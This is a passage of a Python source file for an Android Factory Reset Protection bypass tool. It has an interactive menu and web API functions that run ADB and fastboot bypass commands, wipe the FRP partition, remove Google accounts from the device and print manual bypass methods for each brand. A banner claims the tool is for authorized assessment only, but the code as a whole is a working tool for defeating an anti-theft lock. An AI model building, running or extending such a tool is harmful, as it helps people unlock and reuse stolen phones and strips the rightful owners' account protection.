            console.print(f"\n[cyan]▶ Running fastboot bypass for {self.config.name}...[/cyan]")

        success = False
        serial = self._serial()
        for cmd in self.config.fastboot_commands:
            if "reboot" in cmd.lower():
                continue
            if not silent and RICH_AVAILABLE:
                console.print(f"  [dim]→ {cmd}...[/dim]")

            code, out, err = fastboot_command(cmd, serial=serial)

            if code == 0:
                if not silent and RICH_AVAILABLE:
                    console.print(f"  [green]✓ {cmd} — OK[/green]")
                success = True
            else:
                if not silent and RICH_AVAILABLE:
                    console.print(f"  [red]✗ {cmd} — Failed: {err}[/red]")

            self.results.append({
                "command": cmd,
                "success": code == 0,
                "output": out,
                "error": err,
            })

        fastboot_command("fastboot reboot", serial=serial)
        if not silent and RICH_AVAILABLE:
            console.print("[cyan]↻ Rebooting device...[/cyan]")

        return success

    def get_manual_methods(self) -> List[Dict[str, Any]]:
        """Return manual bypass methods as JSON-serializable data."""
        return [asdict(m) for m in self.config.methods]

    def get_notes(self) -> List[str]:
        """Return brand-specific notes."""
        return list(self.config.notes)

    def print_manual_methods(self) -> None:
        """Print manual bypass instructions for the brand."""
        if RICH_AVAILABLE:
            console.print(f"\n[bold cyan]📋 Manual Bypass Methods for {self.config.name}[/bold cyan]")

            table = Table(show_header=True, header_style="bold cyan")
            table.add_column("Method", style="cyan")
            table.add_column("Difficulty", style="yellow")
            table.add_column("Success Rate", style="green")
            table.add_column("USB Debugging", style="blue")
            table.add_column("Bootloader Unlock", style="magenta")

            for method in self.config.methods:
                table.add_row(
                    method.name,
                    method.difficulty,
                    method.success_rate,
                    "✓" if method.requires_usb_debugging else "✗",
                    "✓" if method.requires_bootloader_unlock else "✗",
                )

            console.print(table)

            # Print detailed steps for each method
            for method in self.config.methods:
                console.print(f"\n[bold]{method.name}[/bold]")
                console.print(f"  [dim]{method.description}[/dim]")

                if method.manual_steps:
                    console.print("  [bold]Steps:[/bold]")
                    for i, step in enumerate(method.manual_steps, 1):
                        console.print(f"    {i}. {step}")

                if method.adb_steps:
                    console.print("  [bold]ADB Commands:[/bold]")
                    for cmd in method.adb_steps:
                        console.print(f"    [green]{cmd}[/green]")

                if method.fastboot_steps:
                    console.print("  [bold]Fastboot Commands:[/bold]")
                    for cmd in method.fastboot_steps:
                        console.print(f"    [yellow]{cmd}[/yellow]")

        # Text fallback
        else:
            print(f"\n--- Manual Methods for {self.config.name} ---")
            for method in self.config.methods:
                print(f"\n{method.name} [{method.difficulty}] - {method.success_rate}")
                print(f"  {method.description}")

    def print_notes(self) -> None:
        """Print brand-specific notes."""
        if self.config.notes:
            if RICH_AVAILABLE:
                console.print(f"\n[bold yellow]📌 {self.config.name} Notes:[/bold yellow]")
                for note in self.config.notes:
                    console.print(f"  • {note}")
            else:
                print(f"\nNotes for {self.config.name}:")
                for note in self.config.notes:
                    print(f"  - {note}")

    def generate_report(self) -> str:
        """Generate a text report of bypass attempts."""
        timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        report_path = OUTPUT_DIR / f"frp_bypass_report_{self.config.brand_id.value}_{timestamp}.txt"

        lines = []
        lines.append("=" * 60)
        lines.append(f"FRP Bypass Report — {self.config.name}")
        lines.append(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        lines.append("=" * 60)
        lines.append(f"Device Model: {self.state.get('device_model', 'Unknown')}")
        lines.append(f"Android Version: {self.state.get('android_version', 'Unknown')}")
        lines.append(f"ADB Authorized: {self.state.get('adb_authorized', False)}")
        lines.append(f"Bootloader Unlock Required: {self.config.bootloader_unlock}")
        lines.append("")

        lines.append("Commands Executed:")
        for result in self.results:
            status = "✓" if result["success"] else "✗"
            lines.append(f"  {status} {result.get('description', result['command'])}")

        lines.append("")
        lines.append("Methods Available:")
        for method in self.config.methods:
            lines.append(f"  - {method.name} [{method.difficulty}]")
            lines.append(f"    {method.description}")

        lines.append("")
        lines.append("Notes:")
        for note in self.config.notes:
            lines.append(f"  • {note}")

        lines.append("=" * 60)
        lines.append("End of Report")
        lines.append("=" * 60)

        report_text = "\n".join(lines)

        report_path.write_text(report_text)
        return str(report_path)


# ─── Web API Helpers ────────────────────────────────────────────────────────

def get_missing_tools() -> List[str]:
    """Return list of required tools not found on PATH."""
    return [tool for tool in REQUIRED_TOOLS if not check_tool(tool)]


def get_brands_list() -> List[Dict[str, str]]:
    """Return all supported brands for the web UI."""
    from visual_guides import get_brand_logo_url
    db = build_brand_database()
    brands = [
        {"id": brand.value, "name": config.name, "logo": get_brand_logo_url(brand.value)}
        for brand, config in db.items()
    ]
    return sorted(brands, key=lambda b: b["name"])


def resolve_brand(brand_id: str) -> Brand:
    """Resolve a brand id string to a Brand enum member."""
    db = build_brand_database()
    brand = Brand.from_string(brand_id)
    if brand not in db:
        raise ValueError(f"Unknown brand: {brand_id}")
    return brand


def detect_brand_from_state(state: Dict[str, Any]) -> Optional[str]:
    """Auto-detect brand id from device state (ADB or fastboot)."""
    db = build_brand_database()
    engine = BypassEngine(db[Brand.GENERIC], state)
    detected = engine.detect_brand_from_device()
    return detected.value if detected else None


def run_auto_bypass_action(brand_id: Optional[str] = None, state: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    """Run one-click auto bypass for the web API."""
    if state is None:
        state = check_device_state()

    brand_id = brand_id or detect_brand_from_state(state) or Brand.GENERIC.value
    brand = resolve_brand(brand_id)
    db = build_brand_database()
    engine = BypassEngine(db[brand], state)

    auto_result = engine.run_auto_bypass(silent=True)
    report_path = engine.generate_report()

    return {
        "success": auto_result.get("success", False),
        "brand": brand_id,
        "brand_name": db[brand].name,
        "action": "auto",
        "steps_taken": auto_result.get("steps_taken", []),
        "message": auto_result.get("message", ""),
        "frp_cleared": auto_result.get("frp_cleared"),
        "next_step": auto_result.get("next_step"),
        "recommended_method": state.get("recommended_method"),
        "results": engine.results,
        "notes": engine.get_notes(),
        "report_path": report_path,
    }


def run_google_removal_action(state: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    """Remove Google accounts and clear GSF binding."""
    if state is None:
        state = check_device_state()

    if not state.get("adb_authorized"):
        return {
            "success": False,
            "action": "google_remove",
            "error": "ADB not authorized. Accept USB debugging on the device.",
            "google_accounts": state.get("google_accounts", []),
            "results": [],
        }

    brand_id = detect_brand_from_state(state) or Brand.GENERIC.value
    brand = resolve_brand(brand_id)
    db = build_brand_database()
    engine = BypassEngine(db[brand], state)
    success = engine.run_google_account_removal(silent=True)
    report_path = engine.generate_report()

    return {
        "success": success,
        "action": "google_remove",
        "brand": brand_id,
        "google_accounts": state.get("google_accounts", []),
        "accounts_removed": state.get("google_accounts", []),
        "results": engine.results,
        "report_path": report_path,
    }


def run_partition_wipe_action(brand_id: str, state: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    """Run partition-level FRP wipe via fastboot."""
    if state is None:
        state = check_device_state()

    brand = resolve_brand(brand_id)
    db = build_brand_database()
    engine = BypassEngine(db[brand], state)
    success = engine.run_partition_wipe(silent=True)
    report_path = engine.generate_report()

    return {
        "success": success,
        "brand": brand_id,
        "brand_name": db[brand].name,
        "action": "partition_wipe",
        "bootloader_locked": state.get("bootloader_locked"),
        "results": engine.results,
        "notes": engine.get_notes(),
        "report_path": report_path,
    }


def validate_bypass_prerequisites(action: str, state: Dict[str, Any]) -> Optional[str]:
    """Return an error message if bypass prerequisites are not met."""
    if action == "adb":
        if not state.get("adb_device"):
            return "No ADB device connected. Plug in via USB and enable USB debugging."
        if not state.get("adb_authorized"):
            return "ADB device is unauthorized. Accept the USB debugging prompt on the phone."
    elif action == "fastboot":
        if not state.get("fastboot_device") and not state.get("adb_device"):
            return "No device detected. Connect via USB (ADB or fastboot mode)."
    return None


def list_reports() -> List[Dict[str, Any]]:
    """List saved bypass reports."""
    reports = []
    for path in sorted(OUTPUT_DIR.glob("frp_bypass_report_*.txt"), reverse=True):
        stat = path.stat()
        reports.append({
            "name": path.name,
            "modified": datetime.fromtimestamp(stat.st_mtime).strftime("%Y-%m-%d %H:%M:%S"),
            "size": stat.st_size,
        })
    return reports


def read_report(filename: str) -> str:
    """Read a report file by name (basename only)."""
    safe_name = Path(filename).name
    path = OUTPUT_DIR / safe_name
    if not path.exists() or not path.is_file():
        raise FileNotFoundError(f"Report not found: {safe_name}")
    return path.read_text(encoding="utf-8")


def run_bypass_action(brand_id: str, action: str, state: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    """Run ADB or fastboot bypass and return structured results for the web API."""
    if state is None:
        state = check_device_state()

    prereq_error = validate_bypass_prerequisites(action, state)
    if prereq_error:
        return {
            "success": False,
            "brand": brand_id,
            "action": action,
            "error": prereq_error,
            "results": [],
            "notes": [],
            "report_path": None,
        }

    brand = resolve_brand(brand_id)
    db = build_brand_database()
    engine = BypassEngine(db[brand], state)

    if action == "adb":
        success = engine.run_adb_bypass(silent=True)
    elif action == "fastboot":
        success = engine.run_fastboot_bypass(silent=True)
    else:
        raise ValueError(f"Unknown action: {action}")

    report_path = engine.generate_report()
    return {
        "success": success,
        "brand": brand_id,
        "brand_name": db[brand].name,
        "action": action,
        "results": engine.results,
        "notes": engine.get_notes(),
        "report_path": report_path,
    }


def get_brand_details(brand_id: str) -> Dict[str, Any]:
    """Return manual methods, notes, and visual guides for a brand."""
    from visual_guides import get_brand_visuals, COMMON_SCREENS
    brand = resolve_brand(brand_id)
    db = build_brand_database()
    config = db[brand]
    engine = BypassEngine(config, {})
    visuals = get_brand_visuals(brand_id)
    return {
        "id": brand.value,
        "name": config.name,
        "logo": visuals["logo"],
        "methods": engine.get_manual_methods(),
        "notes": engine.get_notes(),
        "dialer_codes": config.dialer_codes,
        "bootloader_unlock": config.bootloader_unlock,
        "screen_references": COMMON_SCREENS,
    }


def save_uploaded_image(file_storage) -> Dict[str, str]:
    """Save an uploaded screenshot and return metadata."""
    from werkzeug.utils import secure_filename

    if not file_storage or not file_storage.filename:
        raise ValueError("No file provided.")

    ext = Path(file_storage.filename).suffix.lower()
    allowed = {".png", ".jpg", ".jpeg", ".webp", ".gif"}
    if ext not in allowed:
        raise ValueError(f"Unsupported file type. Allowed: {', '.join(sorted(allowed))}")

    file_storage.seek(0, os.SEEK_END)
    size = file_storage.tell()
    file_storage.seek(0)
    if size > 10 * 1024 * 1024:
        raise ValueError("File too large. Maximum size is 10 MB.")

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_base = secure_filename(Path(file_storage.filename).stem) or "screenshot"
    filename = f"{timestamp}_{safe_base}{ext}"
    path = UPLOAD_DIR / filename
    file_storage.save(path)

    return {
        "filename": filename,
        "url": f"/api/uploads/{filename}",
        "size": size,
        "uploaded_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }


def get_screen_guidance(brand_id: str, screen_id: str) -> Dict[str, Any]:
    """Return help guidance for a brand and screen type."""
    from visual_guides import get_screen_help
    return get_screen_help(brand_id, screen_id)


# ─── Interactive Menu ───────────────────────────────────────────────────────

def print_banner() -> None:
    """Print the tool banner."""
    if RICH_AVAILABLE:
        console.print(Panel.fit(BANNER, style="bold cyan"))
        console.print(f"[bold green]Date:[/bold green] {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        console.print("[bold yellow]⚠ Authorized Security Assessment Only — Ensure you have permission[/bold yellow]\n")
    else:
        print(BANNER)
        print(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("⚠ Authorized Security Assessment Only\n")


def menu_select_brand(db: Dict[Brand, BrandConfig]) -> Brand:
    """Interactive brand selection menu."""
    brands = list(db.keys())

    if RICH_AVAILABLE:
        console.print("[bold cyan]Select device brand:[/bold cyan]")
        for i, brand in enumerate(brands, 1):
            console.print(f"  [green]{i:2}.[/green] {db[brand].name}")

        while True:
            choice = Prompt.ask("Enter number or brand name", default="1")
            if choice.isdigit():
                idx = int(choice) - 1
                if 0 <= idx < len(brands):
                    return brands[idx]
            try:
                return Brand.from_string(choice)
            except Exception:
                pass
            console.print("[red]Invalid choice. Try again.[/red]")
    else:
        print("Select device brand:")
        for i, brand in enumerate(brands, 1):
            print(f"  {i:2}. {db[brand].name}")

        while True:
            choice = input("Enter number or brand name [1]: ").strip() or "1"
            if choice.isdigit():
                idx = int(choice) - 1
                if 0 <= idx < len(brands):
                    return brands[idx]
            brand = Brand.from_string(choice)
            if brand in db:
                return brand
            print("Invalid choice. Try again.")


def print_device_state(state: Dict[str, Any]) -> None:
    """Print current device connection state."""
    display_fields = [
        ("Connection", state.get("connection_mode", "none")),
        ("Serial", state.get("serial") or "—"),
        ("Manufacturer", state.get("manufacturer") or "—"),
        ("Brand", state.get("product_brand") or "—"),
        ("Model", state.get("device_model") or "—"),
        ("Codename", state.get("device_codename") or "—"),
        ("Android", state.get("android_version") or "—"),
        ("SDK", state.get("android_sdk") or "—"),
        ("Security Patch", state.get("security_patch") or "—"),
        ("Bootloader", "Locked" if state.get("bootloader_locked") is True else "Unlocked" if state.get("bootloader_locked") is False else "Unknown"),
        ("FRP Locked", str(state.get("frp_locked", "Unknown"))),
        ("Battery", f"{state['battery_level']}%" if state.get("battery_level") is not None else "—"),
        ("Hardware", state.get("hardware") or "—"),
        ("Platform", state.get("platform") or "—"),
        ("Chipset", f"{state.get('chipset_vendor', '—')} ({state.get('chipset_soc', '—')})"),
        ("Google Accounts", ", ".join(state.get("google_accounts") or []) or "None detected"),
        ("FRP Type", state.get("frp_type") or "—"),
    ]

    if RICH_AVAILABLE:
        title = "Device Detected" if state.get("connected") else "No Device Connected"
        table = Table(title=title, show_header=True, header_style="bold cyan")
        table.add_column("Property", style="cyan")
        table.add_column("Value", style="green")
        for label, value in display_fields:
            table.add_row(label, str(value))
        if state.get("device_count", 0) > 1:
            table.add_row("Devices Found", str(state["device_count"]))
        console.print(table)
    else:
        print("\n--- Device State ---")
        for label, value in display_fields:
            print(f"{label}: {value}")
        print()


def check_dependencies() -> bool:
    """Verify required external tools are available."""
    missing = [tool for tool in REQUIRED_TOOLS if not check_tool(tool)]
    if missing:
        msg = f"Missing required tools: {', '.join(missing)}"
        if RICH_AVAILABLE:
            console.print(f"[red]{msg}[/red]")
            console.print("[yellow]Install Android platform-tools and ensure adb/fastboot are in PATH.[/yellow]")
        else:
            print(msg)
        return False
    return True


def main_menu() -> None:
    """Main interactive CLI loop."""
    if not check_dependencies():
        sys.exit(1)

    db = build_brand_database()

    while True:
        print_banner()
        state = check_device_state()
        print_device_state(state)

        if RICH_AVAILABLE:
            console.print("[bold cyan]Main Menu[/bold cyan]")
            console.print("  [green]1.[/green] One-click auto bypass (recommended)")
            console.print("  [green]2.[/green] Select brand and run ADB bypass")
            console.print("  [green]3.[/green] Partition-level FRP wipe (fastboot)")
            console.print("  [green]4.[/green] Remove Google account (ADB)")
            console.print("  [green]5.[/green] Show manual bypass methods")
            console.print("  [green]6.[/green] Refresh device state")
            console.print("  [green]7.[/green] Exit")
            choice = Prompt.ask("Select option", choices=["1", "2", "3", "4", "5", "6", "7"], default="1")
        else:
            print("Main Menu")
            print("  1. One-click auto bypass (recommended)")
            print("  2. Select brand and run ADB bypass")
            print("  3. Partition-level FRP wipe (fastboot)")
            print("  4. Remove Google account (ADB)")
            print("  5. Show manual bypass methods")
            print("  6. Refresh device state")
            print("  7. Exit")
            choice = input("Select option [1]: ").strip() or "1"

        if choice == "7":
            if RICH_AVAILABLE:
                console.print("[cyan]Goodbye.[/cyan]")
            else:
                print("Goodbye.")
            break

        if choice == "6":
            continue

        brand: Optional[Brand] = None
        if choice in ("1", "2", "3", "4", "5"):
            engine_probe = BypassEngine(db[Brand.GENERIC], state)
            if choice in ("1", "3", "4"):
                brand = engine_probe.detect_brand_from_device()
                if brand is None:
                    if RICH_AVAILABLE:
                        console.print("[yellow]Could not auto-detect brand. Using Generic profile.[/yellow]")
                    else:
                        print("Could not auto-detect brand. Using Generic profile.")
                    brand = Brand.GENERIC
            elif choice in ("2", "5"):
                brand = menu_select_brand(db)

        if brand is None:
            continue

        config = db[brand]
        engine = BypassEngine(config, state)

        if choice == "1":
            result = engine.run_auto_bypass()
            engine.print_notes()
            report = engine.generate_report()
            if RICH_AVAILABLE:
                console.print(f"\n[green]{result.get('message', 'Auto bypass finished.')}[/green]")
                console.print(f"[green]Report saved:[/green] {report}")
            else:
                print(result.get("message", "Auto bypass finished."))
                print(f"\nReport saved: {report}")
        elif choice == "2":
            engine.run_adb_bypass()
            engine.print_notes()
            report = engine.generate_report()
            if RICH_AVAILABLE:
                console.print(f"\n[green]Report saved:[/green] {report}")
            else:
                print(f"\nReport saved: {report}")
        elif choice == "3":
            engine.run_partition_wipe()
            engine.print_notes()
            report = engine.generate_report()
            if RICH_AVAILABLE:
                console.print(f"\n[green]Report saved:[/green] {report}")
            else:
                print(f"\nReport saved: {report}")
        elif choice == "4":
            engine.run_google_account_removal()
            engine.print_notes()
            report = engine.generate_report()
            if RICH_AVAILABLE:
                console.print(f"\n[green]Report saved:[/green] {report}")
            else:
                print(f"\nReport saved: {report}")
        elif choice == "5":
            engine.print_manual_methods()
            engine.print_notes()

        if RICH_AVAILABLE:
            if not Confirm.ask("\nReturn to main menu?", default=True):
                break
        else:
            again = input("\nReturn to main menu? [Y/n]: ").strip().lower()
            if again in ("n", "no"):
                break


def main() -> None:
    if len(sys.argv) > 1 and sys.argv[1] in ("--web", "web"):
        from web_server import run_web_server
        run_web_server()
        return

    try:
        main_menu()
    except KeyboardInterrupt:
        if RICH_AVAILABLE:
            console.print("\n[yellow]Interrupted.[/yellow]")
        else:
            print("\nInterrupted.")
        sys.exit(0)


if __name__ == "__main__":
    main()